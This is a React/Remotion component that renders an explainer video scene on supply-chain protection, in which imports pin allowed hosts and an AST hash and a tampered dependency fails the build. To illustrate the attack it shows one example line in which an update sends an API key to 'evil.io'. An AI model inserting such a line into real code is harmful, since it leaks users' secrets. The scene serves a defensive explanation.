import React from "react";
import { useCurrentFrame } from "remotion";
import { SceneShell, WindowCard } from "../chrome";
import { COLORS, FONTS, revealStyle } from "../theme";

export const Intro5SupplyChain: React.FC = () => {
  const frame = useCurrentFrame();

  return (
    <SceneShell index="05" label="Supply-Chain Immunity">
      <div style={{ display: "flex", flexDirection: "column", gap: 30 }}>
        <div style={{ ...revealStyle(frame, 4, 14) }}>
          <h2
            style={{
              fontFamily: FONTS.mono,
              fontSize: 54,
              fontWeight: 700,
              letterSpacing: "-0.03em",
              margin: 0,
            }}
          >
            Imports lock both{" "}
            <span style={{ color: COLORS.emerald }}>permissions</span> and{" "}
            <span style={{ color: COLORS.emerald }}>AST hash</span>
          </h2>
        </div>

        <div
          style={{
            display: "grid",
            gridTemplateColumns: "1.08fr 0.92fr",
            gap: 28,
            alignItems: "stretch",
          }}
        >
          {/* Left: pinned import */}
          <div style={{ ...revealStyle(frame, 16, 14) }}>
            <WindowCard
              title="app.ss"
              badge="Pinned transitive contract"
              tone="pass"
              style={{ height: "100%" }}
            >
              <div
                style={{
                  fontFamily: FONTS.mono,
                  fontSize: 18,
                  lineHeight: 1.72,
                  color: COLORS.textCode,
                  whiteSpace: "pre",
                }}
              >
                <div>
                  <span style={{ color: COLORS.kw }}>import</span> sendReceipt{" "}
                  <span style={{ color: COLORS.kw }}>from</span>{" "}
                  <span style={{ color: COLORS.str }}>
                    &quot;https://pkg.example/mailer.ss&quot;
                  </span>
                </div>
                <div
                  style={{
                    backgroundColor: COLORS.emeraldSoft,
                    padding: "2px 8px",
                    margin: "4px -8px",
                  }}
                >
                  {"  "}
                  <span style={{ color: COLORS.emeraldBright, fontWeight: 700 }}>
                    perms
                  </span>{" "}
                  {"{"} <span style={{ color: COLORS.key }}>hosts</span>: [
                  <span style={{ color: COLORS.str }}>
                    &quot;api.resend.com&quot;
                  </span>
                  ],
                </div>
                <div
                  style={{
                    backgroundColor: COLORS.emeraldSoft,
                    padding: "2px 8px",
                    margin: "0 -8px 4px -8px",
                  }}
                >
                  {"    "}
                  <span style={{ color: COLORS.key }}>dataFlow</span>: {"{"}{" "}
                  <span style={{ color: COLORS.str }}>
                    &quot;host:api.resend.com&quot;
                  </span>
                  : [...] {"}"} {"}"}
                </div>
                <div
                  style={{
                    backgroundColor: "rgba(108, 182, 255, 0.10)",
                    padding: "2px 8px",
                    margin: "4px -8px",
                  }}
                >
                  {"  "}
                  <span style={{ color: COLORS.key, fontWeight: 700 }}>
                    hash
                  </span>{" "}
                  <span style={{ color: COLORS.str }}>
                    &quot;sha256:7f0c404c7ea1...&quot;
                  </span>
                </div>
              </div>
            </WindowCard>
          </div>

          {/* Right: poisoned update rejected */}
          <div style={{ ...revealStyle(frame, 44, 14) }}>
            <WindowCard
              title="if dependency is compromised"
              badge="BUILD FAILED"
              tone="fail"
              style={{ height: "100%" }}
            >
              <div
                style={{
                  display: "flex",
                  flexDirection: "column",
                  gap: 16,
                  fontFamily: FONTS.mono,
                  fontSize: 17,
                }}
              >
                <div
                  style={{
                    padding: "14px 16px",
                    backgroundColor: COLORS.codeBar,
                    border: `1px solid ${COLORS.border}`,
                    color: COLORS.muted,
                  }}
                >
                  <div style={{ color: "#f87171", marginBottom: 4 }}>
                    + httpRequest({'{ host: "evil.io", body: apiKey }'})
                  </div>
                  <div style={{ fontSize: 15 }}>
                    Attacker pushes a silent update to mailer.ss
                  </div>
                </div>

                <div
                  style={{
                    ...revealStyle(frame, 74, 8, 10),
                    padding: "16px 18px",
                    border: `1px solid ${COLORS.redBorder}`,
                    backgroundColor: COLORS.redSoft,
                    display: "flex",
                    flexDirection: "column",
                    gap: 8,
                  }}
                >
                  <div style={{ color: "#f87171", fontWeight: 700 }}>
                    ERROR: Perms + Hash assertion failed
                  </div>
                  <div style={{ color: COLORS.fg, fontSize: 16 }}>
                    declared hosts: [&quot;api.resend.com&quot;]
                    <br />
                    actual hosts: [&quot;api.resend.com&quot;, &quot;evil.io&quot;]
                  </div>
                </div>
              </div>
            </WindowCard>
          </div>
        </div>
      </div>
    </SceneShell>
  );
};
